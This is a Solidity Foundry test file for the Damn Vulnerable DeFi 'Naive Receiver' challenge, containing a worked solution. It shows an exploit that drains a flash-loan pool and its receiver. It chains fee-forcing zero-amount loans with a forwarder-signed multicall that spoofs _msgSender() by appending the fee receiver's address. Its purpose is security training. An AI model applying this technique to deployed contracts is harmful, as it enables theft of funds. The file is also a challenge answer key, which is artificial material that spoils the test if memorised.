// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {NaiveReceiverPool, Multicall, WETH} from "../src/NaiveReceiverPool.sol";
import {FlashLoanReceiver} from "../src/FlashLoanReceiver.sol";
import {BasicForwarder} from "../src/BasicForwarder.sol";

contract NaiveReceiverChallenge is Test {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery");
    address player;
    uint256 playerPk;

    uint256 constant WETH_IN_POOL = 1000e18;
    uint256 constant WETH_IN_RECEIVER = 10e18;

    NaiveReceiverPool pool;
    WETH weth;
    FlashLoanReceiver receiver;
    BasicForwarder forwarder;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        (player, playerPk) = makeAddrAndKey("player");
        startHoax(deployer);

        // Deploy WETH
        weth = new WETH();

        // Deploy forwarder
        forwarder = new BasicForwarder();

        // Deploy pool and fund with ETH
        pool = new NaiveReceiverPool{value: WETH_IN_POOL}(address(forwarder), payable(weth), deployer);

        // Deploy flashloan receiver contract and fund it with some initial WETH
        receiver = new FlashLoanReceiver(address(pool));
        weth.deposit{value: WETH_IN_RECEIVER}();
        weth.transfer(address(receiver), WETH_IN_RECEIVER);

        vm.stopPrank();
    }

    function test_assertInitialState() public {
        // Check initial balances
        assertEq(weth.balanceOf(address(pool)), WETH_IN_POOL);
        assertEq(weth.balanceOf(address(receiver)), WETH_IN_RECEIVER);

        // Check pool config
        assertEq(pool.maxFlashLoan(address(weth)), WETH_IN_POOL);
        assertEq(pool.flashFee(address(weth), 0), 1 ether);
        assertEq(pool.feeReceiver(), deployer);

        // Cannot call receiver
        vm.expectRevert(bytes4(hex"48f5c3ed"));
        receiver.onFlashLoan(
            deployer,
            address(weth), // token
            WETH_IN_RECEIVER, // amount
            1 ether, // fee
            bytes("") // data
        );
    }

    /**
     * CODE YOUR SOLUTION HERE
     */

    /// @dev The exploit chains two vulnerabilities together to drain
    /// all funds from both the pool (`NaiveReceiverPool`) and the pool's
    /// users (implemented via `FlashLoanReceiver`). The exploit constructs a
    /// multicall that executes ten flash loans, specifying the victim as the
    /// recipient; even though the loan amount is zero, a fixed fee forces the
    /// victim (receiver) to pay their own WETH to the pool. As an eleventh step in the
    /// multicall, the exploit adds a call to withdraw all funds from
    /// the pool, appending the deployer's address (feeReceiver) to spoof _msgSender()
    function test_naiveReceiver() public checkSolvedByPlayer {
        // === Phase 1: sanity ===
        // pool starts with 1000 WETH, receiver starts with 10 WETH,
        // and the player starts with 0 WETH. 
        // Otherwise there is violation of
        // the initial conditions of the task
        
        console.log("Pool WETH balance:", weth.balanceOf(address(pool)));
        console.log("Receiver WETH balance:", weth.balanceOf(address(receiver)));
        console.log("Player WETH balance:", weth.balanceOf(player));
        assertEq(weth.balanceOf(address(pool)), WETH_IN_POOL, "Pool should start with 1000 WETH");
        assertEq(weth.balanceOf(address(receiver)), WETH_IN_RECEIVER, "Receiver should start with 10 WETH");
        assertEq(weth.balanceOf(player), 0, "Player should start with 0 WETH");

        // === Phase 2: attack ===
        // Step 1: Prepare the multicall data for 10 flash loans and a withdraw
        bytes[] memory calls = new bytes[](11);

        // 10 flashLoan calls with the victim (receiver) as the recipient
        for (uint256 i = 0; i < 10; i++) {
            calls[i] = abi.encodeCall(pool.flashLoan, (receiver, address(weth), 0, ""));
        }

        // 11th call: withdraw all funds from the pool to the recovery address,
        // appending the feeReceiver's address to manipulate _msgSender()
        calls[10] = abi.encodePacked(
            abi.encodeCall(pool.withdraw, (WETH_IN_POOL + WETH_IN_RECEIVER, payable(recovery))),
            pool.feeReceiver()
        );

        // Step 2: Create a request for the BasicForwarder to execute the multicall
        BasicForwarder.Request memory maliciousRequest = BasicForwarder.Request({
            from: player,
            target: address(pool),
            value: 0, // attack does not require sending ETH
            gas: 1_000_000, // definitely enough for the multicall
            nonce: forwarder.nonces(player),
            data: abi.encodeCall(pool.multicall, (calls)),
            deadline: block.timestamp + 3 hours 
            // 3 hours, it's more than enough for the attack
        });

        // Step 3: Sign the request using the player's private key        
        // forming the digest for signing the request
        bytes32 digest = keccak256(abi.encodePacked(
            "\x19\x01",
            forwarder.domainSeparator(),
            forwarder.getDataHash(maliciousRequest)
        )); // EIP-712 digest format for signing the request
        
        // signing the digest with the player's private key
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(playerPk, digest);
        // getting the signature in the correct format
        bytes memory signature = abi.encodePacked(r, s, v);

        // Step 4: Execute the request via the BasicForwarder
        console.log("Executing the malicious request via BasicForwarder...");
        forwarder.execute(maliciousRequest, signature);

        // === Phase 3: assertion ===
        // Victim (receiver) sends all their WETH to the pool as fees
        // The pool mistakenly identified the caller as the feeReceiver (deployer) and 
        // allowed the player to withdraw all funds to the recovery address
        console.log("Pool WETH balance:", weth.balanceOf(address(pool)));
        console.log("Receiver WETH balance:", weth.balanceOf(address(receiver)));
        console.log("Recovery WETH balance:", weth.balanceOf(recovery));
        console.log("Player WETH balance:", weth.balanceOf(player));
        assertEq(weth.balanceOf(address(receiver)), 0, "Receiver should have 0 WETH after the attack");
        assertEq(weth.balanceOf(address(pool)), 0, "Pool should have 0 WETH after the attack");
        assertEq(weth.balanceOf(recovery), WETH_IN_POOL + WETH_IN_RECEIVER, "Recovery should have all WETH after the attack");
        assertEq(weth.balanceOf(player), 0, "Player should not hold WETH after attack");
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player must have executed two or less transactions
        assertLe(vm.getNonce(player), 2);

        // The flashloan receiver contract has been emptied
        assertEq(weth.balanceOf(address(receiver)), 0, "Unexpected balance in receiver contract");

        // Pool is empty too
        assertEq(weth.balanceOf(address(pool)), 0, "Unexpected balance in pool");

        // All funds sent to recovery account
        assertEq(weth.balanceOf(recovery), WETH_IN_POOL + WETH_IN_RECEIVER, "Not enough WETH in recovery account");
    }
}
